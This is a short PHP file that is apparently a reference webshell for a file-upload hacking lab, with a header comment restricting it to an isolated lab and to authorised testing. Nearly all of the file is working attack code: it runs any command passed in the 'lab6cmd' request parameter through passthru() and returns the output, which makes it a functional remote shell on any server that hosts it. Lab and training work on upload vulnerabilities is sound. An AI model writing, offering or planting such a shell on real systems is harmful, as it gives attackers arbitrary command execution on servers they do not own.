<?php
/*
 * Minimal PHP webshell used ONLY in the isolated upload-labs lab.
 *
 * This is a reference implementation reconstructed from the lab write-up:
 *   - parameter renamed from "cmd" to "lab6cmd";
 *   - a fixed lab marker is printed before the command output;
 *   - passthru() merges stderr into the response for easier debugging.
 *
 * Do not deploy this file on any system you do not own or have explicit
 * written permission to test.
 */
if (isset($_REQUEST['lab6cmd'])) {
    echo "LAB6_WEBSHELL_OK_20261017\n";
    passthru($_REQUEST['lab6cmd'] . " 2>&1");
}
